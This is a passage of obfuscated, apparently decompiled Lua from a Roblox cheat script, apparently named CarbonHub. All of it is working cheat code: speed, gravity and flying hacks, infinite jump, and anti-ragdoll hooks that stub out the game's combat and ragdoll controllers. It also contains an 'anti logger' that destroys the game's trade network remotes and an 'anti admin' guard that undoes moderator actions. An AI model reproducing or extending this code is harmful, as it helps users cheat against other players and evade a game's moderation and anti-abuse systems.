              end)
            end
          end)
        end
        sweepCarpet()
        killSitAnim()
        local moveDir = hum.MoveDirection
        local v = hrp.AssemblyLinearVelocity
        local speed = settings.carpetSpeedValue or 50
        if moveDir.Magnitude > 0.1 then
          hrp.AssemblyLinearVelocity = Vector3.new(moveDir.X * speed, v.Y, moveDir.Z * speed)
        else
          hrp.AssemblyLinearVelocity = Vector3.new(0, v.Y, 0)
        end
      end
      task.spawn(function()
        while running2 do
          runService3.Heartbeat:Wait()
          pcall(carpetStep)
        end
        resetCarpet()
      end)
    end
    task.spawn(function()
      local v_829 = nil
      local num_63 = 0
      local num_64 = 0
      local num_65 = 0
      local function fn_200()
        fn_138("speed")
      end
      local function fn_201(p_483, p_484)
        return fn_140("speed", p_483, p_484)
      end
      local flag_49 = false
      local num_66 = 0
      local speedAndGravity = profiler:Wrap("Speed and gravity", function(p_485)
        if not (settings.speed or settings.gravityOn or settings.carpetOn) then
          fn_200()
          return
        end
        local character23 = localPlayer2.Character
        if character23 ~= v_829 then
          v_829 = character23
          flag_49 = false
          num_66 = 0
          fn_200()
        end
        if not v_829 or not v_829.Parent then
          fn_200()
          return
        end
        if flag_35 or flag_27 then
          fn_200()
          return
        end
        if state2.carpetControlActive then
          fn_200()
          return
        end
        local humanoidRootPart3 = v_829:FindFirstChild("HumanoidRootPart")
        local humanoid7 = v_829:FindFirstChildWhichIsA("Humanoid")
        if not humanoidRootPart3 or not humanoid7 or humanoid7.Health <= 0 then
          fn_200()
          return
        end
        local moveDirection = humanoid7.MoveDirection
        local v_830 = moveDirection.Magnitude >= 0.05
        if flag_49 and not v_830 then
          num_66 = tick() + 0.08
        end
        flag_49 = v_830
        if tick() < num_66 then
          fn_200()
          actions._cf248(humanoidRootPart3, Vector3.new(0, humanoidRootPart3.AssemblyLinearVelocity.Y, 0))
          return
        end
        local v_831 = not v_830
        if v_831 then
          local v_832 = humanoid7:GetState()
          if
            v_832 ~= Enum.HumanoidStateType.Physics
            and v_832 ~= Enum.HumanoidStateType.Ragdoll
            and v_832 ~= Enum.HumanoidStateType.FallingDown
            and v_832 ~= Enum.HumanoidStateType.Freefall
            and v_832 ~= Enum.HumanoidStateType.Jumping
          then
            local assemblyLinearVelocity2 = humanoidRootPart3.AssemblyLinearVelocity
            if
              assemblyLinearVelocity2.X * assemblyLinearVelocity2.X
                  + assemblyLinearVelocity2.Z * assemblyLinearVelocity2.Z
                > 1
              and not fn_139("speed")
            then
              actions._cf248(humanoidRootPart3, Vector3.new(0, assemblyLinearVelocity2.Y, 0))
            end
          end
        end
        if
          settings.carpetOn
          and settings._0b0b102fa328
          and localPlayer2:GetAttribute("Stealing") == nil
          and not actions._cf240(v_829)
        then
          if num_65 <= tick() then
            if num_64 == 0 or num_63 >= 0.1 then
              num_63 = 0
              num_64 += 1
              actions._cf242()
              if num_64 >= 5 then
                num_64 = 0
                num_65 = tick() + 3
              end
            else
              num_63 += p_485
            end
          end
        else
          num_63 = 0
          num_64 = 0
          num_65 = 0
        end
        local v_833 = localPlayer2:GetAttribute("Stealing") ~= nil
        local v_834 = actions.isGiantPotionActive()
        local v_835, v_836
        if actions._cf240(v_829) ~= nil and not v_833 then
          v_835 = settings.carpetSpeedValue
          v_836 = settings.carpetOn
        elseif v_834 then
          v_835 = state2.deliverySlowActive and math.max(1, settings.giantSpeedValue - 5)
            or settings.giantSpeedValue
          v_836 = settings.giantOn and settings.speed
        elseif v_833 then
          v_835 = state2.deliverySlowActive and math.max(1, actions.getStealingSpeed() - 5)
            or actions.getStealingSpeed()
          v_836 = settings.stealOn and settings.speed
        else
          v_835 = settings.speedValue
          v_836 = settings.walkOn and settings.speed
        end
        local v_837 = settings.gravityOn
        local v_838 = not v_836
        if v_838 and not v_837 then
          fn_200()
          return
        end
        local y4 = humanoidRootPart3.AssemblyLinearVelocity.Y
        if v_837 then
          local v_839 = settings.gravityValue or 196.2
          y4 = math.clamp(y4, -500, 500) - (v_839 - 196.2) * p_485
        end
        if v_838 then
          fn_200()
          local assemblyLinearVelocity3 = humanoidRootPart3.AssemblyLinearVelocity
          local v_840 = humanoid7:GetState()
          local v_841 = v_840 == Enum.HumanoidStateType.Physics
            or v_840 == Enum.HumanoidStateType.Ragdoll
            or v_840 == Enum.HumanoidStateType.FallingDown
            or v_840 == Enum.HumanoidStateType.Freefall
            or v_840 == Enum.HumanoidStateType.Jumping
          local v_842 = math.sqrt(
            assemblyLinearVelocity3.X * assemblyLinearVelocity3.X
              + assemblyLinearVelocity3.Z * assemblyLinearVelocity3.Z
          )
          local max3 = math.max
          local v_843 = humanoid7.WalkSpeed or 16
          local num_67 = 4
          local v_844 = max3(v_843, 16) + num_67
          if not v_841 and v_842 > v_844 then
            local v_845 = v_844 / v_842
            local v_846 = actions._cf248
            local new7 = Vector3.new
            local v_847 = assemblyLinearVelocity3.X * v_845
            y4 = v_837 and y4 or assemblyLinearVelocity3.Y
            v_846(humanoidRootPart3, new7(v_847, y4, assemblyLinearVelocity3.Z * v_845), v_837)
          elseif v_837 then
            local flag_50 = true
            actions._cf248(
              humanoidRootPart3,
              Vector3.new(assemblyLinearVelocity3.X, y4, assemblyLinearVelocity3.Z),
              flag_50
            )
          end
          return
        end
        if v_831 then
          local v_848 = humanoid7:GetState()
          fn_200()
          if v_848 == Enum.HumanoidStateType.Freefall or v_848 == Enum.HumanoidStateType.Jumping then
            if v_837 then
              local flag_51 = true
              actions._cf248(
                humanoidRootPart3,
                Vector3.new(
                  humanoidRootPart3.AssemblyLinearVelocity.X,
                  y4,
                  humanoidRootPart3.AssemblyLinearVelocity.Z
                ),
                flag_51
              )
            end
          else
            local v_849 = actions._cf248
            local new8 = Vector3.new
            local num_68 = 0
            y4 = v_837 and y4 or humanoidRootPart3.AssemblyLinearVelocity.Y
            v_849(humanoidRootPart3, new8(num_68, y4, 0), v_837)
          end
        else
          local unit5 = moveDirection.Unit
          if fn_201(humanoidRootPart3, Vector3.new(unit5.X * v_835, 0, unit5.Z * v_835)) then
            if v_837 then
              local flag_52 = true
              actions._cf248(
                humanoidRootPart3,
                Vector3.new(
                  humanoidRootPart3.AssemblyLinearVelocity.X,
                  y4,
                  humanoidRootPart3.AssemblyLinearVelocity.Z
                ),
                flag_52
              )
            end
          else
            actions._cf248(humanoidRootPart3, Vector3.new(unit5.X * v_835, y4, unit5.Z * v_835), true)
          end
        end
      end, "elapsed")
      while running2 do
        local v_850 = math.min(task.wait(0.03) or 0.03, 0.033333333333333333)
        speedAndGravity(v_850)
      end
    end)
    local fn_202
    do
      local rec_53 = { conns = {} }
      local function fn_204()
        for _, el_109 in ipairs(rec_53.conns) do
          local function fn_203()
            el_109:Disconnect()
          end
          fn_203()
        end
        table.clear(rec_53.conns)
      end
      fn_202 = function(p_486)
        fn_204()
        if not p_486 then
          return
        end
        rec_53.pending = false
        rec_53.conns[#rec_53.conns + 1] = trackConnection2(userInputService3.JumpRequest:Connect(function()
          if running2 and settings.infJump then
            rec_53.pending = true
          end
        end))
        local conns2 = rec_53.conns
        local v_851 = #rec_53.conns + 1
        local v_852 = trackConnection2
        local heartbeat5 = runService3.Heartbeat
        local connect6 = heartbeat5.Connect
        local infiniteJump = profiler:Wrap("Infinite jump", function()
          if not running2 or not settings.infJump then
            return
          end
          local character24 = localPlayer2.Character
          local v_853 = character24 and character24:FindFirstChild("HumanoidRootPart")
          character24 = character24 and character24:FindFirstChildOfClass("Humanoid")
          if not v_853 or not character24 or character24.Health <= 0 then
            rec_53.pending = false
            return
          end
          if flag_19 or isBindingKey then
            rec_53.pending = false
            return
          end
          local flag_53 = false
          local function fn_205()
            flag_53 = userInputService3:GetFocusedTextBox() ~= nil
          end
          fn_205()
          if flag_53 then
            rec_53.pending = false
            return
          end
          local v_854 = rec_53.pending or character24.Jump
          rec_53.pending = false
          local v_855 = not v_854
          if v_855 then
            local function fn_206()
              v_854 = userInputService3:IsKeyDown(Enum.KeyCode.Space)
            end
            fn_206()
          end
          if v_855 then
            return
          end
          if character24.PlatformStand then
            character24.PlatformStand = false
          end
          local v_856 = v_853.AssemblyRootPart or v_853
          local assemblyLinearVelocity4 = v_856.AssemblyLinearVelocity
          actions._cf248(v_856, Vector3.new(assemblyLinearVelocity4.X, 40, assemblyLinearVelocity4.Z), true)
        end, "elapsed")
        conns2[v_851] = v_852(connect6(heartbeat5, infiniteJump))
      end
    end
    actions._cf285 = function(p_487)
      settings.antiLogger = p_487
      if not p_487 or not v_331 then
        return
      end
      task.spawn(function()
        local net = replicatedStorage.Packages:WaitForChild("Net")
        local v_857 = require(replicatedStorage:WaitForChild("Controllers"):WaitForChild("TradeController"))
        if type(v_857) ~= "table" then
          return
        end
        local tbl_105 = {}
        local tbl_106 = {}
        local tbl_107 = {}
        local tbl_108 = {}
        local fn_207 = nil
        fn_207 = function(p_488)
          local str_31 = "function"
          if type(p_488) ~= str_31 or tbl_107[p_488] then
            return
          end
          tbl_107[p_488] = true
          local v_858 = v_331(p_488)
          if v_858 then
            for _, el_110 in pairs(v_858) do
              local v_859 = typeof(el_110) == "Instance" and el_110.Parent == net
              local v_860
              if v_859 then
                v_860 = el_110:IsA("RemoteEvent") or el_110:IsA("RemoteFunction")
              else
                v_860 = v_859
              end
              if v_860 then
                if not tbl_108[el_110] then
                  tbl_108[el_110] = true
                  tbl_105[#tbl_105 + 1] = el_110
                  tbl_106[el_110.Name] = true
                end
              else
                local str_32 = "function"
                if type(el_110) == str_32 then
                  fn_207(el_110)
                end
              end
            end
          end
          if v_332 then
            local v_861 = v_332(p_488)
            if v_861 then
              for _, el_111 in ipairs(v_861) do
                fn_207(el_111)
              end
            end
          end
        end
        for _, el_112 in pairs(v_857) do
          fn_207(el_112)
        end
        for _, el_113 in ipairs(tbl_105) do
          local function fn_208()
            el_113:Destroy()
          end
          fn_208()
        end
        for _, el_114 in ipairs(net:GetChildren()) do
          if tbl_106[el_114.Name] then
            local function fn_209()
              el_114:Destroy()
            end
            fn_209()
          end
        end
      end)
    end
    do
      local tbl_109 = {
        "HeadScale",
        "BodyDepthScale",
        "BodyHeightScale",
        "BodyProportionScale",
        "BodyTypeScale",
        "BodyWidthScale",
      }
      local tbl_110 = {}
      local hipHeight = nil
      actions._cf286 = function()
        local character25 = localPlayer2.Character
        local v_862 = character25 and character25:FindFirstChildOfClass("Humanoid")
        if not v_862 or not v_862.Sit or v_862.SeatPart then
          state2.sitSince = nil
          return
        end
        if actions._cf240 and actions._cf240(character25) then
          state2.sitSince = nil
          return
        end
        local startedAt16 = os.clock()
        if not state2.sitSince then
          state2.sitSince = startedAt16
          return
        end
        if startedAt16 - state2.sitSince < 0.4 then
          return
        end
        state2.sitSince = nil
        v_862.Sit = false
        local function fn_210()
          v_862:ChangeState(Enum.HumanoidStateType.GettingUp)
        end
        fn_210()
      end
      actions._cf287 = function(p_489)
        local v_863 = p_489 or localPlayer2.Character
        if not running2 or not v_863 or v_863 ~= localPlayer2.Character or state2.origChar == v_863 then
          return
        end
        local humanoid8 = v_863:FindFirstChildOfClass("Humanoid")
        if not humanoid8 then
          return
        end
        hipHeight = humanoid8.HipHeight
        tbl_110 = {}
        for _, el_115 in ipairs(tbl_109) do
          local v_864 = humanoid8:FindFirstChild(el_115)
          if v_864 then
            tbl_110[el_115] = v_864.Value
          end
        end
        state2.origSize = setmetatable({}, { __mode = "k" })
        state2.origCF = setmetatable({}, { __mode = "k" })
        if v_863 then
          for _, el_116 in ipairs(v_863:GetDescendants()) do
            if el_116:IsA("BasePart") then
              state2.origSize[el_116] = el_116.Size
            elseif el_116:IsA("Attachment") then
              state2.origCF[el_116] = el_116.CFrame
            end
          end
        end
        state2.origChar = v_863
      end
      trackConnection2(localPlayer2.CharacterAdded:Connect(function(p_490)
        if v_635 then
          local function fn_211()
            v_635:Disconnect()
          end
          fn_211()
          v_635 = nil
        end
        flag_35 = false
        flag_27 = false
        state2.semiFloating = false
        actions._cf272()
        task.wait(0.1)
        if not running2 or localPlayer2.Character ~= p_490 then
          return
        end
        local function fn_212()
          local v_865 = fn_110()
          if v_865 then
            v_865:Enable()
          end
        end
        fn_212()
        actions._cf287(p_490)
        local function fn_213()
          if actions._cf288 then
            actions._cf288(p_490)
          end
        end
        fn_213()
      end))
      task.spawn(function()
        task.wait(0.5)
        actions._cf287()
      end)
      local tbl_111 = {}
      local tbl_112 = {}
      local v_866 = nil
      local function fn_215()
        for idx_44 = #tbl_111, 1, -1 do
          local function fn_214()
            tbl_111[idx_44]:Disconnect()
          end
          fn_214()
          tbl_111[idx_44] = nil
        end
        table.clear(tbl_111)
        for k_44, el_117 in pairs(tbl_112) do
          el_117:Disconnect()
          tbl_112[k_44] = nil
        end
        v_866 = nil
      end
      local onT31 = function(p_491)
        if not running2 or not p_491:IsA("BasePart") or tbl_112[p_491] then
          return
        end
        if p_491.Anchored then
          p_491.Anchored = false
        end
        tbl_112[p_491] = p_491:GetPropertyChangedSignal("Anchored"):Connect(function()
          if running2 and p_491.Anchored then
            p_491.Anchored = false
          end
        end)
      end
      local onS1402 = function(p_492)
        if not running2 or not p_492 or p_492 ~= localPlayer2.Character or v_866 == p_492 then
          return
        end
        fn_215()
        tbl_111[#tbl_111 + 1] = p_492.ChildAdded:Connect(onT31)
        v_866 = p_492
        tbl_111[#tbl_111 + 1] = p_492.ChildRemoved:Connect(function(p_493)
          local v_867 = tbl_112[p_493]
          if v_867 then
            v_867:Disconnect()
            tbl_112[p_493] = nil
          end
        end)
        for _, el_118 in ipairs(p_492:GetChildren()) do
          onT31(el_118)
        end
      end
      actions._cf289 = function()
        fn_215()
      end
      trackConnection2(localPlayer2.CharacterAdded:Connect(onS1402))
      if localPlayer2.Character then
        onS1402(localPlayer2.Character)
      end
      state2.rigBase = setmetatable({}, { __mode = "k" })
      local v_868 = setmetatable({}, { __mode = "k" })
      state2.acList = {}
      state2.acBase = v_868
      actions._cf290 = function(p_494)
        if not running2 or not p_494 or p_494 ~= localPlayer2.Character then
          return
        end
        local v_869 = state2.rigBaseChar == p_494
        if v_869 then
          v_869 = not state2.rigSnapshotDirty
          if not v_869 then
            v_869 = (state2.rigBaseN or 0) >= 10
          end
        end
        if v_869 then
          return
        end
        if state2.rigBaseChar ~= p_494 then
          state2.acBase = setmetatable({}, { __mode = "k" })
        end
        local v_870 = setmetatable({}, { __mode = "k" })
        local num_69 = 0
        local tbl_113 = {}
        for _, el_119 in ipairs(p_494:GetDescendants()) do
          local className = el_119.ClassName
          if className == "BallSocketConstraint" or className == "HingeConstraint" then
            v_870[el_119] = true
            num_69 += 1
          elseif className == "AnimationConstraint" then
            tbl_113[#tbl_113 + 1] = el_119
          end
        end
        local v_871 = state2
        local v_872 = state2
        state2.rigBase = v_870
        v_871.rigBaseN = num_69
        v_872.rigBaseChar = p_494
        state2.acList = tbl_113
        state2.rigSnapshotDirty = false
      end
      actions._cf291 = function()
        local acList2 = state2.acList
        local acBase2 = state2.acBase
        for idx_45 = 1, #acList2 do
          local v_873 = acList2[idx_45]
          if v_873.Parent and v_873.Enabled and v_873.MaxTorque > 0 then
            local tbl_114 = acBase2[v_873]
            if not tbl_114 then
              tbl_114 = {}
              acBase2[v_873] = tbl_114
            end
            local maxTorque = v_873.MaxTorque
            local maxForce = v_873.MaxForce
            tbl_114.t = maxTorque
            tbl_114.f = maxForce
          end
        end
      end
      actions._cf234 = function()
        local acList3 = state2.acList
        for idx_46 = 1, #acList3 do
          local v_874 = acList3[idx_46]
          if v_874.Parent and (not v_874.Enabled or v_874.MaxTorque == 0) then
            return true
          end
        end
        return false
      end
      actions._cf292 = function()
        local acList4 = state2.acList
        local acBase3 = state2.acBase
        for idx_47 = 1, #acList4 do
          local v_875 = acList4[idx_47]
          if v_875.Parent then
            local v_876 = acBase3[v_875]
            if not v_875.Enabled then
              v_875.Enabled = true
            end
            v_876 = v_876 and v_876.t or 3000
            if v_875.MaxTorque == 0 then
              v_875.MaxTorque = v_876
            end
          end
        end
      end
      actions._cf293 = function(p_495)
        if state2.rigBase[p_495] then
          return true
        end
        local name3 = p_495.Name
        return name3:sub(-10) == "BallSocket" or name3:sub(-6) == "Socket"
      end
      actions._cf294 = function()
        local character26 = localPlayer2.Character
        if not character26 then
          return
        end
        for _, el_120 in ipairs(character26:GetDescendants()) do
          if el_120:IsA("Motor6D") and el_120.Name:sub(1, #sessionTag) == sessionTag then
            el_120:Destroy()
          end
        end
      end
      actions.ragdollCleanup = function(p_496)
        if state2.resetting then
          return
        end
        local character27 = localPlayer2.Character
        if not character27 then
          return
        end
        local humanoid9 = character27:FindFirstChildOfClass("Humanoid")
        local startedAt17 = os.clock()
        actions._cf292()
        for _, el_121 in ipairs(character27:GetChildren()) do
          if el_121.ClassName ~= "Humanoid" and el_121:IsA("BasePart") and el_121.Anchored then
            el_121.Anchored = false
          end
        end
        profiler:Measure("Ragdoll / Restore anchors", os.clock() - startedAt17, "sync")
        if p_496 then
          local startedAt18 = os.clock()
          for _, el_122 in ipairs(character27:GetDescendants()) do
            local className2 = el_122.ClassName
            if className2 == "BallSocketConstraint" or className2 == "HingeConstraint" then
              if not actions._cf293(el_122) then
                el_122:Destroy()
              end
            elseif className2 == "Motor6D" and el_122.Name:sub(1, #sessionTag) == sessionTag then
              el_122:Destroy()
            elseif el_122:IsA("BasePart") and el_122.Anchored then
              el_122.Anchored = false
            end
          end
          profiler:Measure("Ragdoll / Rig scan", os.clock() - startedAt18, "sync")
        end
        if humanoid9 then
          local startedAt19 = os.clock()
          local v_877 = humanoid9:GetState()
          if
            humanoid9.PlatformStand
            or v_877 == Enum.HumanoidStateType.Physics
            or v_877 == Enum.HumanoidStateType.Ragdoll
            or v_877 == Enum.HumanoidStateType.FallingDown
            or v_877 == Enum.HumanoidStateType.PlatformStanding
          then
            if humanoid9.PlatformStand then
              humanoid9.PlatformStand = false
            end
            local function fn_216()
              humanoid9:ChangeState(Enum.HumanoidStateType.GettingUp)
            end
            fn_216()
            local function fn_217()
              humanoid9:ChangeState(Enum.HumanoidStateType.Running)
            end
            fn_217()
          end
          local camera8 = world2.CurrentCamera
          if camera8 then
            if camera8.CameraType ~= Enum.CameraType.Custom then
              camera8.CameraType = Enum.CameraType.Custom
            end
            if camera8.CameraSubject ~= humanoid9 then
              camera8.CameraSubject = humanoid9
            end
          end
          if localPlayer2.CameraMode == Enum.CameraMode.LockFirstPerson then
            localPlayer2.CameraMode = Enum.CameraMode.Classic
          end
          local v_878 = fn_110()
          if v_878 then
            local function fn_218()
              v_878:Enable()
            end
            fn_218()
          end
          profiler:Measure("Ragdoll / Humanoid + controls", os.clock() - startedAt19, "elapsed")
        end
      end
      actions.ragdollCleanup = profiler:Wrap("Ragdoll cleanup", actions.ragdollCleanup, "elapsed")
      local environment2 = getgenv and getgenv() or _G
      local str_33 = "__CarbonHubApplyImpulseOrig"
      local str_34 = "__CarbonHubApplyImpulseStub"
      local function fn_219()
        local v_879 = require(services.ReplicatedStorage.Controllers.CombatController)
        if type(v_879) == "table" then
          return v_879
        end
      end
      local function fn_221(p_497, p_498, p_499)
        local v_880 = require(services.ReplicatedStorage.Controllers.CharacterController)
        if type(v_880) ~= "table" then
          return
        end
        local v_881, v_882, v_883 = v_880:GetCharacter()
        if not v_883 then
          return
        end
        local num_70 = 1
        local v_884 = os.clock() + num_70
        while true do
          local flag_54
          if v_883.Anchored then
            flag_54 = false
          else
            flag_54 = not v_883:GetAttribute("NetworkOwnerSet")
          end
          flag_54 = flag_54 or os.clock() >= v_884
          if flag_54 then
            local function fn_220()
              v_883:ApplyImpulse(p_499 * p_498)
            end
            fn_220()
            return
          end
          task.wait()
        end
      end
      local function fn_222()
        if type(environment2[str_33]) == "function" then
          return environment2[str_33]
        end
        return fn_221
      end
      actions._cf295 = function()
        actions._cf296("CombatController", true)
        local v_885 = fn_219()
        if not v_885 then
          return
        end
        local applyImpulse = v_885.ApplyImpulse
        local str_35 = "function"
        if
          type(applyImpulse) == str_35
          and applyImpulse ~= environment2[str_34]
          and debug.info(applyImpulse, "a") ~= 0
        then
          return
        end
        local function fn_223()
          v_885.ApplyImpulse = fn_222()
        end
        fn_223()
      end
      actions._cf297 = function()
        if actions._cf296("CombatController", false) then
          return
        end
        local v_886 = fn_219()
        if not v_886 or type(v_886.ApplyImpulse) ~= "function" then
          return
        end
        local str_36 = "function"
        if type(environment2[str_33]) ~= str_36 then
          local applyImpulse2 = v_886.ApplyImpulse
          local v_887 = applyImpulse2 ~= environment2[str_34]
          if v_887 then
            local num_71 = 0
            v_887 = debug.info(applyImpulse2, "a") ~= num_71
          end
          if v_887 then
            environment2[str_33] = applyImpulse2
          end
        end
        if not environment2[str_34] then
          environment2[str_34] = function() end
        end
        v_886.ApplyImpulse = environment2[str_34]
      end
      local tbl_115 = {}
      local function fn_224(p_500)
        local tbl_116 = {}
        local packages = replicatedStorage:FindFirstChild("Packages")
        packages = packages and packages:FindFirstChild("Net")
        if not packages or type(getconnections) ~= "function" then
          return tbl_116
        end
        for _, el_123 in ipairs(packages:GetChildren()) do
          if el_123:IsA("RemoteEvent") then
            local v_888 = getconnections(el_123.OnClientEvent)
            if type(v_888) == "table" then
              for _, el_124 in ipairs(v_888) do
                local v_889 = el_124.Function
                if v_889 then
                  local v_890 = debug.info(v_889, "s")
                  if type(v_890) == "string" and v_890:find(p_500, 1, true) then
                    tbl_116[#tbl_116 + 1] = el_124
                  end
                end
              end
            end
          end
        end
        return tbl_116
      end
      actions._cf298 = function(p_501)
        local v_891 = tbl_115[p_501]
        if v_891 and #v_891 > 0 then
          local flag_55 = true
          for _, el_125 in ipairs(v_891) do
            if not (function()
              return el_125.Function
            end)() then
              flag_55 = false
              break
            end
          end
          if flag_55 then
            return v_891
          end
        end
        local v_892 = fn_224(p_501)
        tbl_115[p_501] = v_892
        return v_892
      end
      actions._cf296 = function(p_502, p_503)
        local v_893 = actions._cf298(p_502)
        if #v_893 == 0 then
          return false
        end
        for _, el_126 in ipairs(v_893) do
          local function fn_225()
            if p_503 then
              el_126:Enable()
            else
              el_126:Disable()
            end
          end
          fn_225()
        end
        return true
      end
      actions._cf299 = function(p_504)
        state2.ragCutOn = p_504 and true or false
        return actions._cf296("RagdollController", not p_504)
      end
      task.spawn(function()
        while running2 do
          task.wait(2)
          if settings.antiRagdoll then
            actions._cf299(true)
            actions._cf297()
          end
        end
      end)
      actions._cf300 = function()
        local character28 = localPlayer2.Character
        character28 = character28 and character28:FindFirstChildOfClass("Humanoid")
        character28 = character28 and character28:GetState()
        local v_894 = localPlayer2:GetAttribute("RagdollEndTime") or 0
        if world2:GetServerTimeNow() < v_894 then
          state2.ragUntil = math.max(state2.ragUntil or 0, v_894)
        end
        if
          not (
            v_894 > world2:GetServerTimeNow()
            or localPlayer2:GetAttribute("Ragdoll") == true
            or character28 == Enum.HumanoidStateType.Physics
            or character28 == Enum.HumanoidStateType.Ragdoll
          )
        then
          state2.ragdollArmed = true
          return
        end
        state2.ragWindow = tick() + 2
        state2.cleaned = false
        state2.ragDeep = true
        if
          (settings.autoResetOnRagdoll or settings._9a46d16144eb or (settings._987296024612 and (settings._987296024612["On Ragdoll"] or settings._987296024612["ragdoll"])))
          and state2.ragdollArmed ~= false
          and not state2.resetting
          and os.clock() - (state2.lastResetAt or 0) > 2.5
          and localPlayer2.Character ~= state2.lastResetChar
        then
          state2.ragdollArmed = false
          task.spawn(function()
            actions._cf255()
          end)
        end
        if settings.antiRagdoll then
          actions.ragdollCleanup(true)
        end
      end
      actions._cf301 = function()
        local character29 = localPlayer2.Character
        local v_895 = character29 and character29:FindFirstChildOfClass("Humanoid")
        if not character29 or not v_895 then
          return
        end
        if v_462 then
          local v_896 = fn_110()
          if v_896 then
            v_896.moveFunction = v_462.originalMoveFunction
              or function(p_505, p_506, p_507)
                v_462:RequestMove(p_505, p_506, p_507)
              end
          end
        end
        if v_463 and v_463.effects and v_463.effects.Victim then
          v_463.effects.Victim = function() end
        end
        if camera3.CameraSubject ~= v_895 then
          camera3.CameraSubject = v_895
        end
      end
      actions.adminGuardWork = function()
        local character30 = localPlayer2.Character
        local v_897 = character30 and character30:FindFirstChildOfClass("Humanoid")
        if not (character30 and v_897) then
          return
        end
        local humanoidRootPart4 = character30:FindFirstChild("HumanoidRootPart")
        local platformStand
        if humanoidRootPart4 then
          platformStand = v_897.PlatformStand
          if not platformStand then
            local platformStanding = Enum.HumanoidStateType.PlatformStanding
            platformStand = v_897:GetState() == platformStanding
          end
        else
          platformStand = humanoidRootPart4
        end
        if platformStand then
          v_897.PlatformStand = false
          local assemblyLinearVelocity5 = humanoidRootPart4.AssemblyLinearVelocity
          if assemblyLinearVelocity5.Y > 5 then
            actions._cf248(
              humanoidRootPart4,
              Vector3.new(assemblyLinearVelocity5.X, 0, assemblyLinearVelocity5.Z),
              true
            )
            actions.stopRootVelocity(humanoidRootPart4)
          end
          local function fn_226()
            v_897:ChangeState(Enum.HumanoidStateType.GettingUp)
          end
          fn_226()
        end
        if localPlayer2:GetAttribute("GiantPotion") == nil then
          if hipHeight and v_897.HipHeight ~= hipHeight then
            v_897.HipHeight = hipHeight
          end
          if state2.origSize then
            for k_45, el_127 in pairs(state2.origSize) do
              if k_45.Parent and k_45.Size ~= el_127 then
                k_45.Size = el_127
              end
            end
          end
          if state2.origCF then
            for k_46, el_128 in pairs(state2.origCF) do
              if k_46.Parent and k_46.CFrame ~= el_128 then
                k_46.CFrame = el_128
              end
            end
          end
        end
        local startedAt20 = os.clock()
        local v_898 = state2.vfDirty or state2.morphSeen ~= nil and startedAt20 - state2.morphSeen < 3
        if not v_898 then
          v_898 = startedAt20 - (state2.aaSlowT or 0) >= 0.4
        end
        if v_898 then
          state2.aaSlowT = startedAt20
          state2.vfDirty = false
          for _, el_129 in ipairs(character30:GetDescendants()) do
            if el_129.ClassName == "VectorForce" then
              local function fn_227()
                el_129:Destroy()
              end
              fn_227()
            end
          end
          local v_899 = nil
          for _, el_130 in ipairs(character30:GetChildren()) do
            if el_130:IsA("Model") and not el_130:IsA("BackpackItem") then
              v_899 = el_130
              break
            else
              v_899 = nil
            end
          end
          if v_899 then
            state2.morphSeen = startedAt20
            for _, el_131 in ipairs(v_899:GetDescendants()) do
              if
                (el_131:IsA("BasePart") or el_131:IsA("Decal"))
                and el_131.LocalTransparencyModifier ~= 1
              then
                el_131.LocalTransparencyModifier = 1
              end
            end
          end
          if state2.morphSeen and startedAt20 - state2.morphSeen < 3 then
            for _, el_132 in ipairs(character30:GetDescendants()) do
              local v_900 = el_132:IsA("BasePart")
              if v_900 then
                v_900 = not (v_899 and el_132:IsDescendantOf(v_899))
              end
              if v_900 then
                local v_901 = (el_132.Name == "HumanoidRootPart" or el_132.Name == "__HITBOX")
                    and 1
                  or 0
                if el_132.Transparency ~= v_901 then
                  el_132.Transparency = v_901
                end
              end
            end
          end
        end
      end
    end
    actions.adminGuardWork = profiler:Wrap("Admin guard work", actions.adminGuardWork, "elapsed")
    do
      local num_72 = 0
      local heartbeat6 = runService3.Heartbeat
      local connect7 = heartbeat6.Connect
      local antiAdminCallback = profiler:Wrap("Anti admin callback", function()
        if not (running2 and settings.antiAdminPanel) then
          return
        end
        local startedAt21 = os.clock()
        if startedAt21 < num_72 then
          return
        end
        num_72 = startedAt21 + 0.1
        actions.adminGuardWork()
      end, "elapsed")
      trackConnection2(connect7(heartbeat6, antiAdminCallback))
    end
    actions._cf288 = function(p_508)
      if not running2 or not p_508 or p_508 ~= localPlayer2.Character then
        return
      end
      local humanoid10 = p_508:FindFirstChildOfClass("Humanoid")
      if not humanoid10 then
        return
      end
      if state2.ragdollGuardChar == p_508 and state2.ragdollGuardHum == humanoid10 then
        return
      end
      if state2.charConns then
        for _, el_133 in ipairs(state2.charConns) do
          local function fn_228()
            el_133:Disconnect()
          end
          fn_228()
        end
      end
      local tbl_117 = {}
      state2.charConns = tbl_117
      local v_902 = state2
      state2.ragdollGuardChar = p_508
      v_902.ragdollGuardHum = humanoid10
      local function fn_229(p_509)
        tbl_117[#tbl_117 + 1] = p_509
        return p_509
      end
      local getCharacter = function()
        return running2 and localPlayer2.Character == p_508 and state2.charConns == tbl_117
      end
      local flag_56 = false
      state2.ragdollArmed = true
      state2.cleaned = false
      state2.rigSnapshotDirty = true
      actions._cf290(p_508)
      task.delay(1, function()
        if getCharacter() then
          actions._cf290(p_508)
        end
      end)
      task.delay(3, function()
        if getCharacter() then
          actions._cf290(p_508)
        end
      end)
      fn_229(p_508.DescendantAdded:Connect(function(p_510)
        if not getCharacter() then
          return
        end
        local className3 = p_510.ClassName
        if
          className3 == "BallSocketConstraint"
          or className3 == "HingeConstraint"
          or className3 == "AnimationConstraint"
        then
          state2.rigSnapshotDirty = true
        end
        if className3 == "VectorForce" then
          state2.vfDirty = true
        end
        if not settings.antiRagdoll then
          return
        end
        local v_903 = className3 == "VectorForce"
        local v_904
        if v_903 then
          v_904 = v_903
        else
          v_904 = (className3 == "BallSocketConstraint" or className3 == "HingeConstraint")
            and not actions._cf293(p_510)
        end
        if v_904 then
          state2.ragWindow = tick() + 2
          state2.ragDeep = true
          if not flag_56 then
            flag_56 = true
            task.defer(function()
              flag_56 = false
              if getCharacter() and settings.antiRagdoll then
                actions.ragdollCleanup(true)
              end
            end)
          end
        end
      end))
      fn_229(p_508.DescendantRemoving:Connect(function(p_511)
        if not getCharacter() then
          return
        end
        local className4 = p_511.ClassName
        if
          className4 == "BallSocketConstraint"
          or className4 == "HingeConstraint"
          or className4 == "AnimationConstraint"
        then
          state2.rigSnapshotDirty = true
        end
      end))
      fn_229(humanoid10.StateChanged:Connect(function(p_512, p_513)
        if not getCharacter() then
          return
        end
        if p_513 == Enum.HumanoidStateType.Physics or p_513 == Enum.HumanoidStateType.Ragdoll then
          actions._cf300()
        end
      end))
